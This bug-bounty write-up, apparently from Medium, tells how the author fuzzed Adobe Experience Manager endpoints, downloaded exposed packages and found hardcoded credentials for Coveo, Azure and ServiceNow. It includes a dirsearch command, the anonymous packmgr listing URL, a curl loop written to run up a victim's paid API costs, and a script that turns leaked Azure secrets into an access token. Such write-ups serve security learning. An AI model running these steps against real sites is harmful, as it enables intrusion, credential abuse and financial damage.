# How I Hacked an Entire Company’s IT Infrastructure by Uncovering a Critical Bug Through Effective…

- **Source URL:** https://medium.com/@0xbedo/how-i-hacked-an-entire-companys-it-infrastructure-by-uncovering-a-critical-bug-through-effective-8322d4d763a8?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20241126010642/https://medium.com/@0xbedo/how-i-hacked-an-entire-companys-it-infrastructure-by-uncovering-a-critical-bug-through-effective-8322d4d763a8
- **Fetched:** 2026-12-16
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7900 (id 7900)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
## How I Hacked an Entire Company’s IT Infrastructure by Uncovering a Critical Bug Through Effective Reconnaissance

**Hello Hackers I am Beshoy Adel also known as 0xbedo,** This is my first time writing a write-up, and I’m excited to share my findings with you.


**In this writeup** , I’ll delve into how I was able to gain access to critical IT infrastructure and cloud services of my target organization. Through detailed analysis and exploitation of exposed endpoints, hardcoded credentials, and misconfigured access controls.


Let’s mention the website’s name **https://*sub.domain*.com**

during my **active recon** found the target **use AEM as CMS** and **run by java**


First thing i do **collect wordlist to AEM CMS and JSP endpoints**


then i do some **fuzzing** and found some useful endpoint

```
/crx/packmgr/index.jsp
/etc.feed.xml
/crx/bin.ext.json
/crx/.ext.infinity.json
```
when i discover **/etc.feed.xml found**

and get **my attention** this url

**https**://**sub.domain.com/etc/packages.feed.xml**found a lot of

**packages found in this format**

`https://sub.domain.com/etc/packages/{groupOfPackage}/{nameOfPackage}.zip`
by visit any url in the format **can download any package** 

but after dig in packages **didn’t found anything interesting**

then back again to fuzzing in interesting end point using **jsp wordlist**

`dirsearch -u https://sub.domain.com/crx/packmgr/ --random-agent -i 200 -w jsp.txt`
found this endpoint 

https://sub.domain.com**/crx/packmgr/service.jsp**


I asked my friend [DrakenKun](https://medium.com/u/bbd737257cea?source=post_page---user_mention--8322d4d763a8--------------------------------) for assistance in performing operations. However, we discovered that the user is **anonymous** and cannot execute any operation other than **listing all packages** by adding the cmd parameter


```
https://sub.domain.com/crx/packmgr/service.jsp?cmd=ls
```
i **remembered** that i can download the packages using this format


`https://sub.domain.com/etc/packages/{groupOfPackage}/{nameOfPackage}.zip`
then i make simple script to download the all package,

then i dive into the **configuration packages** and **found a lot of hardcoded credentials**


**1- leak all authors emails**

**2- Covo service configuration that paid service**

```
for i in {1..10000}; do
  curl -X GET "https://platform.cloud.coveo.com/rest/search/v2?organizationId={clientId}&q=*" \
    -H "Authorization: Bearer {accesstoken}" \
    -H "Content-Type: application/json";
done
```
**i can lose the organization a lot of money by using simple bash script because this access token is valid**


**3- Valid Credentials to** API manage and provide access to repositories hosted on https://**sub3.domain.com**

4- **ARIA-azure-credential**

```
import requests
# Define the authentication parameters
tenant_id = "{tenant_id}"
client_id = "{client_id}"
client_secret = "{client_secret}"
scope = "https://sub.cloudapp.domain.com/.default"
# URL to get the OAuth token
token_url = f"https://login.microsoftonline.com/{tenant_id}/oauth2/v2.0/token"
# Define the request payload
payload = {
    "grant_type": "client_credentials",
    "client_id": client_id,
    "client_secret": client_secret,
    "scope": scope
}
# Make a POST request to get the token
response = requests.post(token_url, data=payload)
# Check if the request was successful
if response.status_code == 200:
    # Parse the JSON response
    token_response = response.json()
    access_token = token_response.get("access_token")
    print("Access Token:", access_token)
else:
    # If the request failed, print the error
    print("Failed to get the access token:", response.status_code, response.text)
```
- this Python script retrieve OAuth access token using the credentials to can interact with **api** to [https://sub.cloudapp.domain.com/](https://sub.cloudapp.domain.com/)

5- **ServiceNow** (IT Service Management)

using this **leaked credentials** i have all **permissions (create , delete ,edit )**


# conclusion

this write up not technical write up but i show how how a**ctive recon ,search and take note** for target is important maybe will useful in another point.

 **thank you for reading**


# Here are some resources I read during my testing that helped me

## Don’t Forget To follow me on :

**Twitter**: [https://x.com/Besho83298755?t=i8ZwYZSrPwZl1TQz2KN56g&s=09](https://x.com/Besho83298755?t=i8ZwYZSrPwZl1TQz2KN56g&s=09)

**Linkedin**: [http://www.linkedin.com/in/beshoy-adel-0xbedo](http://www.linkedin.com/in/beshoy-adel-0xbedo)

## And DrakenKun’s profile :

Twitter : https://twitter.com/Amr\_MustafaAA

Linkedin : https://www.linkedin.com/in/amr-mustafa11
